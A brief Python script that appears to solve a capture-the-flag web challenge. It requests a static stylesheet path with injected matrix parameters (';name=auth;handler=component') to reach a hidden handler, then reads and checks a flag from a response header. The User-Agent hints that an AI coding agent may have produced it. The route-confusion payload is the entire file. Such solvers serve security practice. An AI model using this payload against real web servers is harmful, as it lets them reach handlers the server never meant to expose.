#!/usr/bin/env python3
from __future__ import annotations

import secrets
import sys
import urllib.request


def main() -> int:
    base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://chal3.teagod.tech:34250"
    nonce = secrets.token_hex(12)
    url = f"{base}/assets/manual.css;name=auth;handler=component?nonce={nonce}"
    req = urllib.request.Request(url, headers={"User-Agent": "codex-nonce-verify"})
    with urllib.request.urlopen(req, timeout=10) as res:
        flag = res.headers.get("X-Web-Flag", "")
        ctype = res.headers.get("Content-Type", "")
        body = res.read(4)
    print(f"NONCE={nonce}")
    print(f"URL={url}")
    print(f"CONTENT_TYPE={ctype}")
    print(f"BODY_MAGIC={body.hex()}")
    print(f"FLAG={flag}")
    if not flag.startswith("NHNC{") or not flag.endswith("}"):
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
